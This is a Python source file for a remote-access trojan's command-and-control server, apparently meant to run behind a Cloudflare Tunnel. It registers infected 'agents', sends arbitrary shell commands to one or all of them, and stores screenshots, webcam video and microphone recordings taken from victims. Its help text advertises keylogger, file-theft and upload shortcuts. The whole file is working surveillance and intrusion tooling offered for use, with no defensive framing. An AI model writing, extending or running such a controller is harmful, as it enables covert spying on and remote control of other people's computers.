#!/usr/bin/env python3
"""
Remote Command Execution Controller
Command and control interface for managing agents via Cloudflare Tunnel
"""

import os
import sys
import json
import time
import socket
import threading
import logging
import uuid
from datetime import datetime
from pathlib import Path
import base64
import queue

DEBUG = False  # Set to True to enable debug prints
# Debug print function
def debug_print(message, level="INFO"):
    if not DEBUG:
        return
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"[DEBUG-{level}] {timestamp}: {message}")
    sys.stdout.flush()

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('controller.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

class AgentSession:
    def __init__(self, agent_id, sock, system_info):
        debug_print(f"Creating new agent session for agent_id: {agent_id}")
        self.agent_id = agent_id
        self.sock = sock
        self.system_info = system_info
        self.session_id = str(uuid.uuid4())
        self.last_heartbeat = time.time()
        self.command_history = []
        self.status = 'active'
        self.result_queue = queue.Queue()
        debug_print(f"Agent session created with session_id: {self.session_id}")
    
    def is_alive(self):
        """Check if session is still active"""
        is_alive = time.time() - self.last_heartbeat < 120  # 2 minutes timeout
        return is_alive

class RemoteController:
    def __init__(self, listen_host='0.0.0.0', listen_port=8080):
        debug_print(f"Initializing RemoteController with listen_host={listen_host}, listen_port={listen_port}")
        self.listen_host = listen_host
        self.listen_port = listen_port
        self.running = False
        self.sessions = {}  # agent_id -> AgentSession
        self.session_lock = threading.Lock()
        
        debug_print(f"Controller initialized on {listen_host}:{listen_port}")
        logger.info(f"Controller initialized on {listen_host}:{listen_port}")
    
    def _send_data(self, sock, data):
        """Send data with length prefix"""
        try:
            message = json.dumps(data).encode('utf-8')
            length = len(message)
            debug_print(f"Controller sending data with length: {length}")
            sock.sendall(length.to_bytes(4, 'big'))
            sock.sendall(message)
            debug_print("Controller data sent successfully")
            return True
        except Exception as e:
            debug_print(f"Controller send error: {e}", level="ERROR")
            logger.error(f"Send error: {e}")
            return False
    
    def _receive_data(self, sock):
        """Receive data with length prefix"""
        try:
            # Receive length
            length_bytes = sock.recv(4)
            if not length_bytes:
                debug_print("Controller: No length bytes received", level="ERROR")
                return None
            length = int.from_bytes(length_bytes, 'big')
            debug_print(f"Controller receiving data with length: {length}")
            
            # Receive data
            data = b''
            while len(data) < length:
                chunk = sock.recv(length - len(data))
                if not chunk:
                    debug_print("Controller: No data chunk received", level="ERROR")
                    return None
                data += chunk
            
            received_data = json.loads(data.decode('utf-8'))
            debug_print(f"Controller received data type: {received_data.get('type', 'unknown')}")
            return received_data
        except Exception as e:
            debug_print(f"Controller receive error: {e}", level="ERROR")
            logger.error(f"Receive error: {e}")
            return None
    
    def _handle_session_init(self, sock, data):
        """Handle agent session initialization"""
        agent_id = data.get('agent_id')
        system_info = data.get('system_info', {})
        
        debug_print(f"New agent connecting: {agent_id}")
        logger.info(f"New agent connecting: {agent_id}")
        logger.info(f"System: {system_info.get('platform', 'Unknown')} {system_info.get('version', 'Unknown')}")
        
        # Create session
        session = AgentSession(agent_id, sock, system_info)
        
        with self.session_lock:
            self.sessions[agent_id] = session
            debug_print(f"Added agent {agent_id} to sessions, total sessions: {len(self.sessions)}")
        
        # Send session acknowledgment
        ack_data = {
            'type': 'session_ack',
            'session_id': session.session_id,
            'status': 'connected'
        }
        
        debug_print(f"Sending session ack to agent {agent_id}")
        self._send_data(sock, ack_data)
        logger.info(f"Session established for agent {agent_id}")
    
    def _handle_heartbeat(self, agent_id, data):
        """Handle agent heartbeat"""
        debug_print(f"Received heartbeat from agent {agent_id}")
        with self.session_lock:
            if agent_id in self.sessions:
                session = self.sessions[agent_id]
                session.last_heartbeat = time.time()
                session.system_info = data.get('system_info', session.system_info)
                debug_print(f"Updated heartbeat for agent {agent_id}")
                
                # Send heartbeat acknowledgment
                ack_data = {
                    'type': 'heartbeat_ack',
                    'timestamp': datetime.now().isoformat()
                }
                self._send_data(session.sock, ack_data)
                debug_print(f"Sent heartbeat ack to agent {agent_id}")
            else:
                debug_print(f"Received heartbeat from unknown agent {agent_id}", level="ERROR")
    
    def _handle_command_result(self, agent_id, data):
        """Handle command execution result"""
        try:
            result = data.get('result', {})
            command_id = result.get('command_id', '')
            debug_print(f"Command {command_id} completed on agent {agent_id}")
            logger.info(f"Command {command_id} completed on agent {agent_id}")
            logger.info(f"Exit code: {result.get('exit_code', -1)}")
            # Screenshot handling
            try:
                import json
                # Try to parse stdout as JSON (for shortcut commands)
                stdout = result.get('stdout', '')
                command = result.get('command', '')
                if command == 'ss' and stdout:
                    try:
                        data_dict = json.loads(stdout)
                        if 'screenshot' in data_dict:
                            img_b64 = data_dict['screenshot']
                            print(f"[Controller] Screenshot base64 size: {len(img_b64)}")
                            logger.info(f"Screenshot base64 size: {len(img_b64)}")
                            i = 0
                            while True:
                                fname = f'screenshot{'' if i == 0 else i}.jpg'
                                if not os.path.exists(fname):
                                    break
                                i += 1
                            with open(fname, 'wb') as f:
                                f.write(base64.b64decode(img_b64))
                            print(f"[Controller] Screenshot saved as {fname}")
                            logger.info(f"Screenshot saved as {fname}")
                        elif 'error' in data_dict:
                            print(f"[Controller] Screenshot error: {data_dict['error']}")
                            logger.error(f"Screenshot error: {data_dict['error']}")
                    except Exception as e:
                        print(f"[Controller] Failed to process screenshot: {e}")
                        logger.error(f"Failed to process screenshot: {e}")
                elif command == 'cam' and stdout:
                    try:
                        data_dict = json.loads(stdout)
                        if 'webcam_video' in data_dict:
                            video_b64 = data_dict['webcam_video']
                            video_format = data_dict.get('format', 'mp4')
                            i = 0
                            while True:
                                fname = f'webcam{'' if i == 0 else i}.{video_format}'
                                if not os.path.exists(fname):
                                    break
                                i += 1
                            with open(fname, 'wb') as f:
                                f.write(base64.b64decode(video_b64))
                            print(f"[Controller] Webcam video saved as {fname}")
                            logger.info(f"Webcam video saved as {fname}")
                        elif 'error' in data_dict:
                            print(f"[Controller] Webcam error: {data_dict['error']}")
                            logger.error(f"Webcam error: {data_dict['error']}")
                    except Exception as e:
                        print(f"[Controller] Failed to process webcam video: {e}")
                        logger.error(f"Failed to process webcam video: {e}")
                elif command == 'mic' and stdout:
                    try:
                        data_dict = json.loads(stdout)
                        if 'audio' in data_dict:
                            audio_b64 = data_dict['audio']
                            audio_format = data_dict.get('format', 'mp3')
                            i = 0
                            while True:
                                fname = f'mic{'' if i == 0 else i}.{audio_format}'
                                if not os.path.exists(fname):
                                    break
                                i += 1
                            with open(fname, 'wb') as f:
                                f.write(base64.b64decode(audio_b64))
                            print(f"[Controller] Microphone audio saved as {fname}")
                            logger.info(f"Microphone audio saved as {fname}")
                        elif 'error' in data_dict:
                            print(f"[Controller] Microphone error: {data_dict['error']}")
                            logger.error(f"Microphone error: {data_dict['error']}")
                    except Exception as e:
                        print(f"[Controller] Failed to process microphone audio: {e}")
                        logger.error(f"Failed to process microphone audio: {e}")
                else:
                    if result.get('stdout'):
                        debug_print(f"STDOUT: {result.get('stdout')}")
                        logger.info(f"STDOUT: {result.get('stdout')}")
                    if result.get('stderr'):
                        debug_print(f"STDERR: {result.get('stderr')}")
                        logger.warning(f"STDERR: {result.get('stderr')}")
            except Exception as e:
                print(f"[Controller] Error handling command result: {e}")
                logger.error(f"Error handling command result: {e}")
            with self.session_lock:
                if agent_id in self.sessions:
                    session = self.sessions[agent_id]
                    session.command_history.append(result)
                    session.result_queue.put(result)
                    debug_print(f"Added command result to history for agent {agent_id}")
                else:
                    debug_print(f"Received command result from unknown agent {agent_id}", level="ERROR")
        except Exception as e:
            print(f"[Controller] Fatal error in _handle_command_result: {e}")
            logger.error(f"Fatal error in _handle_command_result: {e}")

    def _handle_client(self, client_sock, client_addr):
        """Handle individual client connection"""
        debug_print(f"Client connected from {client_addr}")
        logger.info(f"Client connected from {client_addr}")
        agent_id_disconnected = None
        try:
            while True:
                try:
                    data = self._receive_data(client_sock)
                except Exception as e:
                    debug_print(f"Error receiving data from {client_addr}: {e}", level="ERROR")
                    logger.error(f"Error receiving data from {client_addr}: {e}")
                    break
                if not data:
                    debug_print("No data received from client, waiting...", level="WARNING")
                    time.sleep(1)  # Wait a bit before retrying
                    continue
                try:
                    msg_type = data.get('type')
                    agent_id = data.get('agent_id')
                    debug_print(f"Handling message type: {msg_type} from agent: {agent_id}")
                    if msg_type == 'session_init':
                        self._handle_session_init(client_sock, data)
                    elif msg_type == 'heartbeat':
                        self._handle_heartbeat(agent_id, data)
                    elif msg_type == 'command_result':
                        self._handle_command_result(agent_id, data)
                    elif msg_type == 'error':
                        debug_print(f"Agent {agent_id} error: {data.get('error', 'Unknown error')}", level="ERROR")
                        logger.error(f"Agent {agent_id} error: {data.get('error', 'Unknown error')}")
                    else:
                        debug_print(f"Unknown message type: {msg_type}", level="ERROR")
                        logger.warning(f"Unknown message type: {msg_type}")
                except Exception as e:
                    debug_print(f"Error handling message from {client_addr}: {e}", level="ERROR")
                    logger.error(f"Error handling message from {client_addr}: {e}")
        except Exception as e:
            debug_print(f"Client handling error: {e}", level="ERROR")
            logger.error(f"Client handling error: {e}")
        finally:
            # Clean up session
            with self.session_lock:
                for aid, session in list(self.sessions.items()):
                    if session.sock == client_sock:
                        agent_id_disconnected = aid
                        del self.sessions[aid]
                        debug_print(f"Agent {aid} disconnected")
                        logger.info(f"Agent {aid} disconnected")
                        break
            client_sock.close()
            debug_print(f"Client {client_addr} disconnected")
            logger.info(f"Client {client_addr} disconnected")
            if agent_id_disconnected:
                print(f"[Controller] Agent {agent_id_disconnected} disconnected.")
    
    def _cleanup_dead_sessions(self):
        """Remove dead sessions"""
        with self.session_lock:
            dead_sessions = []
            for agent_id, session in self.sessions.items():
                if not session.is_alive():
                    dead_sessions.append(agent_id)
            
            for agent_id in dead_sessions:
                del self.sessions[agent_id]
                logger.info(f"Removed dead session for agent {agent_id}")
    
    def _send_command(self, agent_id, command):
        """Send command to specific agent"""
        with self.session_lock:
            if agent_id not in self.sessions:
                logger.error(f"Agent {agent_id} not found")
                return False
            
            session = self.sessions[agent_id]
            command_data = {
                'type': 'command',
                'id': str(uuid.uuid4()),
                'command': command,
                'timestamp': datetime.now().isoformat()
            }
            
            return self._send_data(session.sock, command_data)
    
    def list_agents(self):
        """List all connected agents"""
        with self.session_lock:
            agents = []
            for agent_id, session in self.sessions.items():
                if session.is_alive():
                    agents.append({
                        'agent_id': agent_id,
                        'session_id': session.session_id,
                        'system_info': session.system_info,
                        'last_heartbeat': session.last_heartbeat,
                        'status': session.status
                    })
            return agents
    
    def execute_command(self, agent_id, command):
        """Execute command on specific agent"""
        if not self._send_command(agent_id, command):
            logger.error(f"Failed to send command to agent {agent_id}")
            return False
        
        logger.info(f"Command sent to agent {agent_id}: {command}")
        return True
    
    def execute_command_all(self, command):
        """Execute command on all connected agents"""
        with self.session_lock:
            agent_ids = list(self.sessions.keys())
        
        results = {}
        for agent_id in agent_ids:
            success = self.execute_command(agent_id, command)
            results[agent_id] = success
        
        return results
    
    def disconnect_agent(self, agent_id):
        """Disconnect specific agent"""
        with self.session_lock:
            if agent_id in self.sessions:
                session = self.sessions[agent_id]
                disconnect_data = {
                    'type': 'disconnect',
                    'reason': 'Controller request'
                }
                self._send_data(session.sock, disconnect_data)
                del self.sessions[agent_id]
                logger.info(f"Disconnected agent {agent_id}")
                return True
            return False
    
    def run_server(self):
        """Run the controller server"""
        self.running = True
        
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server_sock:

            server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server_sock.bind((self.listen_host, self.listen_port))
            server_sock.listen(5)
            
            logger.info(f"Controller listening on {self.listen_host}:{self.listen_port}")
            
            # Start cleanup thread
            cleanup_thread = threading.Thread(target=self._cleanup_loop, daemon=True)
            cleanup_thread.start()
            
            while self.running:
                try:
                    server_sock.settimeout(1)
                    client_sock, client_addr = server_sock.accept()
                    
                    # Handle client in separate thread
                    client_thread = threading.Thread(
                        target=self._handle_client,
                        args=(client_sock, client_addr),
                        daemon=True
                    )
                    client_thread.start()
                    
                except socket.timeout:
                    continue
                except Exception as e:
                    import traceback
                    traceback.print_exc()
                    if self.running:
                        logger.error(f"Server error: {e}")
    
    def _cleanup_loop(self):
        """Periodic cleanup of dead sessions"""
        while self.running:
            time.sleep(30)  # Check every 30 seconds
            self._cleanup_dead_sessions()
    
    def stop(self):
        """Stop the controller"""
        self.running = False
        logger.info("Controller stopping...")

class InteractiveController:
    def __init__(self, controller):
        self.controller = controller
        self.running = True
        self.continue_execution = False
        self.continue_execution_agent_id = None
    
    def _print_agents(self):
        """Print list of connected agents"""
        agents = self.controller.list_agents()
        if not agents:
            print("No agents connected")
            return
        
        print(f"\nConnected Agents ({len(agents)}):")
        print("-" * 80)
        for agent in agents:
            print(f"Agent ID: {agent['agent_id']}")
            print(f"Session: {agent['session_id']}")
            print(f"System: {agent['system_info'].get('platform', 'Unknown')} {agent['system_info'].get('version', 'Unknown')}")
            print(f"Hostname: {agent['system_info'].get('hostname', 'Unknown')}")
            print(f"User: {agent['system_info'].get('user', 'Unknown')}")
            print(f"Last Heartbeat: {datetime.fromtimestamp(agent['last_heartbeat']).strftime('%Y-%m-%d %H:%M:%S')}")
            print("-" * 80)
    
    def _execute_command_interactive(self):
        """Interactive command execution"""
        agents = self.controller.list_agents()
        if not agents:
            print("No agents connected")
            return
        
        print("\nAvailable agents:")
        for i, agent in enumerate(agents):
            print(f"{i+1}. {agent['agent_id']} ({agent['system_info'].get('hostname', 'Unknown')})")
        
        try:
            choice = input("\nSelect agent (number) or 'all' for all agents: ").strip()
            
            if choice.lower() == 'all':
                command = input("Enter command to execute on all agents: ").strip()
                if command:
                    results = self.controller.execute_command_all(command)
                    print(f"Command sent to {len(results)} agents")
            else:
                agent_idx = int(choice) - 1
                if 0 <= agent_idx < len(agents):
                    agent_id = agents[agent_idx]['agent_id']
                    command = input(f"Enter command for agent {agent_id}: ").strip()
                    if command:
                        success = self.controller.execute_command(agent_id, command)
                        if success:
                            print("Command sent successfully")
                        else:
                            print("Failed to send command")
                else:
                    print("Invalid agent selection")
            
        except (ValueError, IndexError):
            print("Invalid input")
        except KeyboardInterrupt:
            print("\nCommand cancelled")

    def _continue_execution_interactive(self):
        """Interactive continue execution"""
        agents = self.controller.list_agents()
        if not agents:
            print("No agents connected")
            return
        
        print("\nConnected agents:")
        for i, agent in enumerate(agents):
            print(f"{i+1}. {agent['agent_id']} ({agent['system_info'].get('hostname', 'Unknown')})")
        
        try:
            choice = input("\nSelect agent to continue execution (number): ").strip()
            agent_idx = int(choice) - 1
            if 0 <= agent_idx < len(agents):
                agent_id = agents[agent_idx]['agent_id']
                if agent_id :
                    self.continue_execution_agent_id = agent_id
                    self.continue_execution = True
                    print(f"Agent {agent_id} set for continuous execution")
                else:
                    print(f"Failed to continue execution for agent {agent_id}")
            else:
                print("Invalid agent selection")
        
        except (ValueError, IndexError):
            print("Invalid input")
        except KeyboardInterrupt:
            print("\nExecution cancelled")
    
    def _disconnect_agent_interactive(self):
        """Interactive agent disconnection"""
        agents = self.controller.list_agents()
        if not agents:
            print("No agents connected")
            return
        
        print("\nConnected agents:")
        for i, agent in enumerate(agents):
            print(f"{i+1}. {agent['agent_id']} ({agent['system_info'].get('hostname', 'Unknown')})")
        
        try:
            choice = input("\nSelect agent to disconnect (number): ").strip()
            agent_idx = int(choice) - 1
            
            if 0 <= agent_idx < len(agents):
                agent_id = agents[agent_idx]['agent_id']
                if self.controller.disconnect_agent(agent_id):
                    print(f"Agent {agent_id} disconnected")
                else:
                    print(f"Failed to disconnect agent {agent_id}")
            else:
                print("Invalid agent selection")
        
        except (ValueError, IndexError):
            print("Invalid input")
    
    def _show_help(self):
        """Show help information"""
        help_text = """
Available Commands:
  list, ls          - List connected agents
  execute, exec     - Execute command on agent(s)
  continue_execution, ce - Continue execution on agent(s)
  disconnect, dc    - Disconnect specific agent
  help, h           - Show this help
  quit, q           - Exit controller

Agent Shortcuts (type as command for agent):
  ss         - Capture Screenshot
  mic        - Record Microphone Audio
  cam        - Capture Webcam Image
  fm         - File Manager (list files)
  kl_start   - Start Keylogger
  kl_stop    - Stop Keylogger
  upload     - Upload File
  download   - Download File
  help       - Show agent help list
    """
        print(help_text)
    
    def _agent_session(self):
        """Persistent session with a selected agent for multiple commands - NEVER breaks until manual disconnect"""
        agents = self.controller.list_agents()
        if not agents:
            print("No agents connected")
            return
        print("\nAvailable agents:")
        for i, agent in enumerate(agents):
            print(f"{i+1}. {agent['agent_id']} ({agent['system_info'].get('hostname', 'Unknown')})")
        try:
            choice = input("\nSelect agent (number): ").strip()
            agent_idx = int(choice) - 1
            if 0 <= agent_idx < len(agents):
                agent_id = agents[agent_idx]['agent_id']
                print(f"\n[Agent {agent_id} session]\nType commands to send to the agent. Type 'exit' to return.\n")
                print(f"Session started with agent {agent_id}. You can now send multiple commands.")
                print("IMPORTANT: This session will stay connected until you type 'exit' - no automatic disconnection!")
                command_count = 0
                consecutive_failures = 0
                max_failures = 5
                
                while True:
                    try:
                        # Check if agent is still connected - if not, try to wait for reconnection
                        if agent_id not in self.controller.sessions:
                            print(f"WARNING: Agent {agent_id} appears disconnected. Waiting for reconnection...")
                            print("The session will continue once the agent reconnects.")
                            time.sleep(2)
                            continue
                        
                        cmd = input("agent> ").strip()
                        command_count += 1
                        
                        if cmd.lower() in ('exit', 'back', 'quit'):
                            print("Exiting agent session.\n")
                            return  # Return to main prompt
                        if not cmd:
                            continue
                        
                        print(f"Sending command: {cmd}")
                        success = self.controller.execute_command(agent_id, cmd)
                        if success:
                            print("Command sent. Waiting for result...")
                            consecutive_failures = 0  # Reset failure counter on success
                            
                            # Wait for result with multiple retries
                            session = self.controller.sessions.get(agent_id)
                            if session:
                                result_received = False
                                retry_count = 0
                                max_retries = 3
                                
                                while not result_received and retry_count < max_retries:
                                    try:
                                        print(f"DEBUG: Waiting for result (attempt {retry_count + 1}/{max_retries})...")
                                        result = session.result_queue.get(timeout=10)  # Shorter timeout
                                        import json
                                        print(f"Result received for command: {cmd}")
                                        print(f"Result:\n{json.dumps(result, indent=2)}")
                                        print(f"Ready for next command...")
                                        print(f"DEBUG: Command #{command_count} completed successfully")
                                        result_received = True
                                        consecutive_failures = 0  # Reset on success
                                    except queue.Empty:
                                        retry_count += 1
                                        print(f"DEBUG: Timeout on attempt {retry_count}, retrying...")
                                        # Check if agent is still connected
                                        if agent_id not in self.controller.sessions:
                                            print("WARNING: Agent disconnected during command. Waiting for reconnection...")
                                            break
                                        time.sleep(1)
                                    except Exception as e:
                                        print(f"ERROR: Error processing result: {e}")
                                        retry_count += 1
                                        time.sleep(1)
                                
                                if not result_received:
                                    print("WARNING: Command may not have completed, but session continues...")
                                    consecutive_failures += 1
                            else:
                                print("WARNING: Session not found for agent, but continuing...")
                                consecutive_failures += 1
                        else:
                            print("WARNING: Failed to send command, but session continues...")
                            consecutive_failures += 1
                        
                        # Only exit if we have too many consecutive failures
                        if consecutive_failures >= max_failures:
                            print(f"ERROR: Too many consecutive failures ({consecutive_failures}). Session may be unstable.")
                            print("You can continue trying commands, or type 'exit' to leave.")
                            consecutive_failures = 0  # Reset to give another chance
                        
                    except KeyboardInterrupt:
                        print("\nSession interrupted. Returning to main menu.")
                        return  # Return to main prompt
                    except Exception as e:
                        print(f"ERROR: Unexpected error in session: {e}")
                        print("DEBUG: Session continues despite error...")
                        consecutive_failures += 1
                        time.sleep(1)
                        continue
            else:
                print("Invalid agent selection")
        except (ValueError, IndexError):
            print("Invalid input")
        except KeyboardInterrupt:
            print("\nSession cancelled")
    
    def run(self):
        """Run interactive controller"""
        # print("\nShutting down controller...")
        print("Remote Command Execution Controller")
        print("Type 'help' for available commands")
        print("=" * 50)
        
        while self.running:
            try:
                command = input("\ncontroller> ").strip().lower()


                if command in ['quit', 'q', 'exit']:
                    self.running = False
                elif command in ['list', 'ls']:
                    self._print_agents()
                elif command in ['execute', 'exec']:
                    self._execute_command_interactive()
                elif command in ['disconnect', 'dc']:
                    self._disconnect_agent_interactive()
                elif command in ['help', 'h']:
                    self._show_help()
                
                elif self.continue_execution:
                    if command:
                        agent_id = self.continue_execution_agent_id
                        if not agent_id:
                            print("No agent selected for continue execution")
                            self.continue_execution = False
                            self.continue_execution_agent_id = None
                            return
                        success = self.controller.execute_command(agent_id, command)
                        if success:
                            print("Command sent successfully")
                        else:
                            print("Failed to send command")
                    else:
                        print("No command provided to continue execution")
                        print("please provide a valid command or use Shortcuts like 'ss', 'mic', 'cam', etc. or View 'help' for more info")
                        continue


                elif command in ["continue_execution", "ce"]:
                    self._continue_execution_interactive()
                elif command:
                    print("Unknown command. Type 'help' for available commands.")
            
            except KeyboardInterrupt:
                print("\nUse 'quit' to exit")
            except EOFError:
                break
        
        print("\nShutting down controller...")

def main():
    # """Main entry point"""
    # debug_print("Starting Remote Command Execution Controller")
    # # Hardcoded host and port
    
    # # Create controller
    # controller = RemoteController(host, port)
    # # Interactive mode only
    # debug_print("Running in interactive mode")
    # # Start server in background thread
    # server_thread = threading.Thread(target=controller.run_server, daemon=True)
    # server_thread.start()
    # # Give server time to start
    # time.sleep(1)
    # # Start interactive interface
    # interactive = InteractiveController(controller)
    # try:
    #     interactive.run()
    # except KeyboardInterrupt:
    #     debug_print("Received keyboard interrupt in interactive mode")
    #     pass
    # finally:
    #     controller.stop()
    """Main entry point"""
    import argparse
    
    debug_print("Starting Remote Command Execution Controller")
    
    parser = argparse.ArgumentParser(description='Remote Command Execution Controller')
    parser.add_argument('--host', default='0.0.0.0', help='Listen host')
    parser.add_argument('--port', type=int, default=8080, help='Listen port')
    parser.add_argument('--no-interactive', action='store_true', help='Run in server-only mode')
    
    args = parser.parse_args()
    
    debug_print(f"Controller arguments: host={args.host}, port={args.port}, no_interactive={args.no_interactive}")
    
    # Create controller
    controller = RemoteController(args.host, args.port)
    
    if args.no_interactive:
        # Server-only mode
        debug_print("Running in server-only mode")
        try:
            controller.run_server()
        except KeyboardInterrupt:
            debug_print("Received keyboard interrupt")
            logger.info("Received interrupt signal")
            controller.stop()
    else:
        # Interactive mode
        debug_print("Running in interactive mode")
        # Start server in background thread
        server_thread = threading.Thread(target=controller.run_server, daemon=True)
        server_thread.start()
        
        # Give server time to start
        time.sleep(1)
        
        # Start interactive interface
        interactive = InteractiveController(controller)
        try:
            interactive.run()
        except KeyboardInterrupt:
            debug_print("Received keyboard interrupt in interactive mode")
            pass
        finally:
            controller.stop()

if __name__ == "__main__":
    main() 